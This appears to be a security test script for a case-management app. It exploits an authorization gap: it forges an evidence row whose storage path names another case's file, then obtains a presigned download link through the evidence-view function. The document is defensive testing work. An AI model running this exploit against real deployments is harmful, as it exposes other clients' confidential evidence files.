// SEC: office forges an evidence row on her own case whose storage_path names ANOTHER case's file.
// capture_source 'email_attachment' skips evidence_validate's path rule; evidence-view's R2_KEY
// regex accepts any cases/<uuid>/tasks/<uuid>/<sha>.<ext>, so the R2 link is presigned for it.
// Steps: (1) orchestrator-free: attacker reads victim key? (cannot: RLS) — so VICTIM_KEY is passed in
// (keys are predictable from sha + ids an operator/office ever saw, or taken from a former case).
// (2) attacker inserts emails(case_id=own) + email_attachments + evidence(r2, victim key).
// (3) CALL_VIEW=1 calls evidence-view for the forged row (needs the function + R2 secrets).
// Evidence rows are permanent: run on hosted only with explicit intent.
import { jwt, rest, log, short, URL_, ANON, TAG, signIn } from './lib.mjs';
const attacker = process.env.ATTACKER || 'office';
const ownCase = process.env.OWN_CASE || 'd0000000-0000-4000-8000-000000000105';
const victimKey = process.env.VICTIM_KEY; if (!victimKey) throw new Error('VICTIM_KEY required');
const sha = victimKey.match(/([0-9a-f]{64})\./)[1];
const t = await jwt(attacker);
const me = (await signIn(attacker)).user.id;
const em = await rest(t, 'POST', 'emails', { body: { gmail_message_id: `${TAG}-${Date.now()}`, from_address: 'sectest@example.invalid', received_at: new Date().toISOString(), subject: TAG, status: 'ignored', case_id: ownCase }, headers: { Prefer: 'return=representation' } });
log('emails insert', em.status, short(em.json, 120));
const att = await rest(t, 'POST', 'email_attachments', { body: { email_id: em.json[0].id, filename: `${TAG}.jpg`, storage_path: `${TAG}/none.jpg`, sha256: sha }, headers: { Prefer: 'return=representation' } });
log('email_attachments insert', att.status, short(att.json, 120));
const ev = await rest(t, 'POST', 'evidence', { body: { case_id: ownCase, evidence_type: 'photo', capture_source: 'email_attachment', email_attachment_id: att.json[0]?.id, storage_backend: 'r2', storage_path: victimKey, sha256: sha, mime_type: 'image/jpeg', captured_by: me, note_text: TAG, original_filename: `${TAG}.jpg` }, headers: { Prefer: 'return=representation' } });
log('evidence insert', ev.status, short(ev.json, 400));
if (process.env.CALL_VIEW && ev.json?.[0]?.id) {
  const r = await fetch(`${URL_}/functions/v1/evidence-view`, { method: 'POST', headers: { apikey: ANON, authorization: `Bearer ${t}`, 'content-type': 'application/json' }, body: JSON.stringify({ evidence_ids: [ev.json[0].id] }) });
  const j = await r.json(); log('evidence-view', r.status, short(j, 300));
  const url = j?.files?.[0]?.url || j?.items?.[0]?.url || JSON.stringify(j).match(/https:[^"]+/)?.[0];
  if (url) { const g = await fetch(url); log('GET presigned', g.status, g.headers.get('content-type'), g.headers.get('content-length')); }
}
